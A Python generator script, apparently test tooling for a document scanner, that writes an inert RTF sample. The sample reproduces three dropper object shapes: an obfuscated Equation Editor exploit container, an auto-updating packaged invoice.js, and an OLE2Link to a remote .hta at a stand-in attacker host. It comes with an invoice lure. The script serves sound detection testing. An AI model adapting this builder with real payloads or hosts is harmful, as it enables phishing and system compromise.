#!/usr/bin/env python3
# scripts/misc/generate_rtf_threat_example.py — inert sample for
# examples/office/malicious-objects.rtf.
#
# An RTF with the three embedded-object shapes RTF droppers use:
#
#   1. Equation Editor (CVE-2017-11882 shape): an OLE 1.0 object of class
#      Equation.3 whose compound file has the Equation 3.0 CLSID and an
#      "Equation Native" stream with an over-long MTEF FONT name. The
#      \objdata hex is obfuscated (junk group, control word, whitespace)
#      and \objclass lies ("Word.Document.8").
#   2. OLE Package with \objupdate: a packaged invoice.js that would be
#      written to %TEMP% and run on double-click.
#   3. OLE2Link (CVE-2017-0199 shape): a StdOleLink compound file whose
#      \x01Ole stream holds a URL moniker to a remote .hta.
#
# Nothing here runs: the "font name" is ASCII filler, the script only
# calls WScript.Echo, and every host is .invalid. Output is deterministic.
#
# Run from the repo root:
#     python scripts/misc/generate_rtf_threat_example.py
import pathlib, struct, sys, uuid

ROOT = pathlib.Path(__file__).resolve().parent.parent.parent
OUT = ROOT / 'examples' / 'office' / 'malicious-objects.rtf'
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
from vba_project_writer import _cfb, NO_STREAM  # noqa: E402

EQUATION_CLSID = '0002CE02-0000-0000-C000-000000000046'
STDOLELINK_CLSID = '00000300-0000-0000-C000-000000000046'
URL_MONIKER_CLSID = '79EAC9E0-BAF9-11CE-8C82-00AA004BA90B'


def cfb(streams, clsid=None) -> bytes:
    """A compound file with `streams` [(name, data)] under the root."""
    entries = [('Root Entry', 5, b'', 1, NO_STREAM)]
    for i, (name, data) in enumerate(streams):
        entries.append((name, 2, data, NO_STREAM, 2 + i if i + 1 < len(streams) else NO_STREAM))
    out = bytearray(_cfb(entries))
    if clsid:
        out[1024 + 80:1024 + 96] = uuid.UUID(clsid).bytes_le   # root entry CLSID
    return bytes(out)


def lpas(s: str) -> bytes:
    b = s.encode('latin-1') + b'\0'
    return struct.pack('<I', len(b)) + b


def ole1_embedded(class_name: str, native: bytes) -> bytes:
    return (struct.pack('<II', 0x0501, 2) + lpas(class_name) + lpas('') + lpas('')
            + struct.pack('<I', len(native)) + native)


def hexdump(b: bytes, width: int = 64) -> str:
    h = b.hex()
    return '\r\n'.join(h[i:i + width] for i in range(0, len(h), width))


def equation_object() -> str:
    # EQNOLEFILEHDR (28 bytes) + MTEF v3 header + FONT record (tag 8).
    mtef = bytes([3, 1, 1, 3, 10]) + bytes([0x0A, 0x01, 0x08, 0x5A, 0x5A]) + b'LOUPE-INERT-SAMPLE-FONT-NAME-OVERFLOW-PADDING' + b'\0'
    hdr = struct.pack('<HIHIIIII', 0x1C, 0x00020000, 0xC2C3, len(mtef), 0, 0, 0, 0)
    native = cfb([('Equation Native', hdr + mtef)], EQUATION_CLSID)
    h = hexdump(ole1_embedded('Equation.3', native))
    # Obfuscation Word ignores: a junk destination, a control word, spaces.
    h = h[:40] + '{\\*\\loupejunk 4142}' + h[40:80] + '\\pard ' + h[80:]
    return ('{\\object\\objemb\\objw380\\objh260{\\*\\objclass Word.Document.8}'
            '{\\*\\objdata ' + h + '}}')


def package_object() -> str:
    script = b'// Loupe sample: inert.\r\nWScript.Echo("This packaged script does nothing.");\r\n'
    tmp = b'C:\\Users\\Public\\AppData\\Local\\Temp\\invoice.js\0'
    native = (struct.pack('<H', 2) + b'invoice.js\0' + b'C:\\Users\\Public\\Documents\\invoice.js\0'
              + struct.pack('<II', 0x00030000, len(tmp)) + tmp + struct.pack('<I', len(script)) + script)
    return ('{\\object\\objemb\\objupdate{\\*\\objclass Package}\\objw1440\\objh480'
            '{\\*\\objdata ' + hexdump(ole1_embedded('Package', native)) + '}}')


def ole2link_object() -> str:
    url = 'http://attacker.example.invalid/template.hta'
    moniker = uuid.UUID(URL_MONIKER_CLSID).bytes_le + struct.pack('<I', (len(url) + 1) * 2) + (url + '\0').encode('utf-16-le')
    ole = struct.pack('<IIII', 0x02000001, 0x00000001, 0, 0) + struct.pack('<I', len(moniker)) + moniker
    native = cfb([('\x01Ole', ole)], STDOLELINK_CLSID)
    return ('{\\object\\objautlink\\objupdate\\rsltpict{\\*\\objclass OLE2Link}\\objw291\\objh230'
            '{\\*\\objdata ' + hexdump(ole1_embedded('OLE2Link', native)) + '}}')


def main() -> None:
    rtf = ('{\\rtf1\\ansi\\deff0{\\fonttbl{\\f0 Calibri;}}\r\n'
           '{\\info{\\title Invoice 2024-0193}{\\author Accounts Payable}}\r\n'
           '\\pard\\f0\\fs22 Please review the attached invoice. Double-click the icon below to open it.\\par\r\n'
           + package_object() + '\\par\r\n'
           + equation_object() + '\\par\r\n'
           + ole2link_object() + '\\par\r\n'
           '}\r\n')
    OUT.write_bytes(rtf.encode('latin-1'))
    sys.stdout.write(f'Wrote {OUT}  ({OUT.stat().st_size} bytes)\n')


if __name__ == '__main__':
    main()
